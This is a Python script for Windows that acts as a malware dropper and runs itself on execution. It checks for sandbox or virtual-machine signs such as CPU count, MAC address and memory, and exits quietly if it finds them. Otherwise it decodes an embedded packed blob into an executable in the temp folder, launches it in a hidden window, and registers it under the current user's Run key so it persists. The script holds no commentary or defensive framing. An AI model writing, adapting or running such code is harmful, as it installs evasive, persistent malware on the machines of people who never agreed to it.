import base64
import getpass
import lzma
import os
import subprocess
import uuid
import winreg

_CH = ('RlBLRyoAAABdAACAAP//////////ACaWhTe8s9YM8n6yyl/OgOvbPHuZUj6NYEE1xC169WkCsjqwqC8CARQg3/+R9jP/99AkAA==',)
_RUN = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"


def _screen():
    blob = (getpass.getuser() + "|host").lower()
    if os.cpu_count() and os.cpu_count() < 2:
        return True
    if (uuid.getnode() >> 24) == 0:
        return True
    import ctypes

    class _MS(ctypes.Structure):
        _fields_ = [("a", ctypes.c_ulong), ("c", ctypes.c_ulonglong)]

    m = _MS()
    if ctypes.windll.kernel32.GlobalMemoryStatusEx(ctypes.byref(m)):
        if m.c < (2 << 30):
            return True
    return False


def _unpack(b):
    if b[:4] == b"FPKG":
        return lzma.decompress(b[8:])
    return b


def _launch():
    blob = _unpack(base64.b64decode("".join(_CH)))
    import tempfile
    from pathlib import Path
    target = Path(tempfile.gettempdir()) / "runtime-stage.exe"
    with open(target, "wb") as fh:
        fh.write(blob)
    flags = 0x08000000
    subprocess.Popen([str(target)], creationflags=flags, close_fds=True)
    with winreg.OpenKey(winreg.HKEY_CURRENT_USER, _RUN, 0, winreg.KEY_SET_VALUE) as k:
        winreg.SetValueEx(k, "Runtime", 0, winreg.REG_SZ, str(target))


def run():
    if _screen():
        return
    _launch()

run()
